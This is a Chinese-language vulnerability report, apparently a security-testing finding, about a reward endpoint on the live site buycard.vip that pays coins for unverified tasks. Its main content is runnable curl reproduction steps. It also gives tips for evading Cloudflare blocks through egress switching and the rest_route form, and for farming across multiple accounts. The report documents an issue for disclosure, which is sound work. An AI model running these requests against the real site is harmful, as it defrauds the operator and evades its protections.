# buycard-growth 任务奖励 verify 不校验任务完成事实（零成本刷 coins）

## 一、结论一句话
`POST /wp-json/buycard-growth/v1/me/tasks/{key}/verify` 对 `bind_email` 与 `x_follow_x` **只信客户端声明**，不校验任何完成事实：
- `bind_email`：从未调用 `/open`、从未做任何绑定动作，直接 verify 即 `200 + 200 coins`；
- `x_follow_x`：只调用 `/open` 取得一个 x.com 外链、等待 5 秒后 verify 即 `200 + 200 coins`（全程未访问 x.com、未关注）。

同一账号无成本取得 400 coins（`coins_per_usd=1000`，约 $0.40），但全部落 `pending`（`available_at=+7 天`），未转化为可用余额，零元结账未达成 → 定级 **low**。若 pending 到期释放，即为可直接抵扣的真实余额（4 个账号即可越过 `min_spend_coins=1000`）。

## 二、前置条件
1. 一个真实 WordPress customer 账号会话：Cookie `wordpress_logged_in_*`（免费注册 + 邮箱验证即可）。
2. 该用户 `/my-account/` 页面 HTML 明文下发的 `X-WP-Nonce`（**非凭据**，页面公开值，无需任何特权）。
3. 出口能干净访问 buycard.vip：先 `GET /wp-links-opml.php` 期望 `200/186B`；出现 `403 "Attention Required"` 即换出口，否则全部阴性作废。
4. 串行节流：每请求间隔 **≥4s**。

## 三、复现步骤（真实可跑）

```bash
T=https://buycard.vip
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 0) 出口自证（必做）
curl -sk -m 30 -A "$UA" "$T/wp-links-opml.php" -o /dev/null -w '%{http_code} %{size_download}\n'
# 期望 200 186

# 1) 带会话打开账号页，取公开 nonce（页面应含 "loggedIn":true 与 "Log out"）
curl -sk -m 30 -A "$UA" -b cookie.txt -c cookie.txt "$T/my-account/" -o account.html
NONCE=$(grep -oE '"nonce":"[a-f0-9]+"' account.html | head -1 | cut -d'"' -f4)
echo "NONCE=$NONCE"

# 2) 基线：钱包全 0、任务全 todo
curl -sk -A "$UA" -b cookie.txt -H "X-WP-Nonce: $NONCE" \
  "$T/wp-json/buycard-growth/v1/me/wallet"
# 期望 200/638B {"coins":{"available":0,"pending":0,"held":0},"coins_per_usd":1000,"min_spend_coins":1000,"spend_enabled":true}
curl -sk -A "$UA" -b cookie.txt -H "X-WP-Nonce: $NONCE" \
  "$T/wp-json/buycard-growth/v1/me/tasks"
# 期望 200/792B 六项全 status:"todo"：bind_email 200 / x_follow_x 200 / join_channel 200 / notifications 200 / first_order 300 / second_order 200，total_coins 1300

# 3) 主证据 A：bind_email 零动作直接 verify（不调用 /open、不绑邮箱）
curl -sk -X POST -A "$UA" -b cookie.txt -H "X-WP-Nonce: $NONCE" \
  -H 'Content-Type: application/json' -d '{}' \
  "$T/wp-json/buycard-growth/v1/me/tasks/bind_email/verify"
# 期望 200/84B {"success":true,"data":{"status":"done","coins":200,"locked":false,"already":false}}

# 4) 主证据 B：x_follow_x 仅 open + 等 5 秒
curl -sk -X POST -A "$UA" -b cookie.txt -H "X-WP-Nonce: $NONCE" \
  -H 'Content-Type: application/json' -d '{}' \
  "$T/wp-json/buycard-growth/v1/me/tasks/x_follow_x/open"
# 期望 200/79B {"success":true,"data":{"url":"https://x.com/BuyCard2024","wait_seconds":5}}

# 立即 verify（用于确认冷却门存在）
curl -sk -X POST -A "$UA" -b cookie.txt -H "X-WP-Nonce: $NONCE" \
  -H 'Content-Type: application/json' -d '{}' \
  "$T/wp-json/buycard-growth/v1/me/tasks/x_follow_x/verify"
# 期望 409/105B {"code":"bcg_task_not_done","message":"Task not completed yet","data":{"status":409,"reason":"too_soon"}}

sleep 6
curl -sk -X POST -A "$UA" -b cookie.txt -H "X-WP-Nonce: $NONCE" \
  -H 'Content-Type: application/json' -d '{}' \
  "$T/wp-json/buycard-growth/v1/me/tasks/x_follow_x/verify"
# 期望 200/84B {"success":true,"data":{"status":"done","coins":200,"locked":false,"already":false}}

# 5) 回读：pending 400、两条 earn_task 流水
curl -sk -A "$UA" -b cookie.txt -H "X-WP-Nonce: $NONCE" \
  "$T/wp-json/buycard-growth/v1/me/wallet"
curl -sk -A "$UA" -b cookie.txt -H "X-WP-Nonce: $NONCE" \
  "$T/wp-json/buycard-growth/v1/me/ledger?page=1&per_page=20"
```

## 四、判据（按顺序看，缺一不可）
1. **无完成事实也发币**：`bind_email` 从未 `/open`、从未调用 `/me/email` 或任何绑定接口，verify 仍 `200 + 200 coins` ⇒ 服务端无完成事实校验。
2. **只校验「开过链接 + 冷却」**：`x_follow_x` `/open` 只返回外链与 `wait_seconds:5`，无任何外部回调/授权校验；5 秒后 verify 即发币，全程未访问 x.com ⇒ 奖励发放只信客户端声明。
3. **真实落库**：`/me/wallet` 的 `coins.pending` 由 0 → 400，`recent`/`ledger` 出现两条 `type:"earn_task"`、`coins:200`、`status:"pending"`、`available_at=+7 天` 的流水 ⇒ 不只是回显。
4. **幂等保护存在但只限单任务**：同一任务二次 verify 返回 `200/82B {"status":"done","coins":200,"locked":true,"already":true}`，同一账号不可重复领；换账号/换任务可重复刷。
5. **抵扣侧边界**：`POST /me/checkout/quote {"items":[{"product_id":11525,"denomination":1,"quantity":1}]}` → `200/306B`，`coins.usable=0`、`coins.balance=0`、`total_after_usd` 等于原价 ⇒ pending 不计入可用余额，零元结账未达成。

## 五、同族测面字典（同批实测，避免浪费请求）
| 端点 | 响应 | 说明 |
|---|---|---|
| `/me/tasks` | 200/792B | 六任务面额：bind_email 200 / x_follow_x 200 / join_channel 200 / notifications 200 / first_order 300 / second_order 200 |
| `/me/tasks/join_channel/open`、`/notifications/open` | 404/1662 | 未注册，仅 verify 注册 |
| `/me/tasks/join_channel/verify`、`/notifications/verify` | 409/108B `{"code":"bcg_task_not_done","reason":"no_telegram"}` | 需 Telegram 绑定 |
| `/me/tasks/first_order/verify`、`second_order/verify` | 400/92B `{"code":"bcg_task_auto","message":"This task completes automatically"}` | 订单类自动完成，不要打 |
| `POST /me/checkin` | 520/16B | `features.checkin=false` 功能关闭，源站致命错误被 CF 合成，不算缺陷 |
| `/me/tasks/zzz_does_not_exist/verify` | 404/1662 | 路由不存在 |

## 六、常见失败原因
1. `X-WP-Nonce` 缺失/过期 → `403 rest_cookie_invalid_nonce`；重新 `GET /my-account/` 取新 nonce。
2. 未登录/会话失效 → `401`；先确认 `/my-account/` 返回 200 且含 `"loggedIn":true`。
3. 同一任务已领过 → `already:true`、不再发币；换新账号或换未领任务。
4. `x_follow_x` verify 打太快 → `409 bcg_task_not_done / reason:"too_soon"`；必须 `open` 后 >5s。
5. 出口被 Cloudflare 拦 → `403 "Attention Required"` / 520；所有阴性作废，换出口重来。
6. 用 `/wp-json/` 路径被 CF 打 520 时，可改 `/?rest_route=/buycard-growth/v1/...` 形态（同站其它 REST 命名空间的通用旁路）。

## 七、影响边界（如实）
- 单账号可无成本取得 **400 coins ≈ $0.40**（`coins_per_usd=1000`）。
- 受 `pending` 7 天冷却与 `min_spend_coins=1000` 限制；未产生任何订单、未获得卡码、未验证 7 天后是否自动转 `available`。
- 若 pending 到期释放，则整条链路转化为可直接抵扣的真实余额；批量账号即可越过最低消费门。

## 八、证伪条件
- 新账号直接 verify `bind_email` 返回非 200 或不发币；
- `x_follow_x` 在 `open` 后 >5s 的 verify 仍返回非 200（说明另有真实关注校验）；
- 7 天后 `available` 仍为 0（pending 永不释放，则整条赚币链路空转）。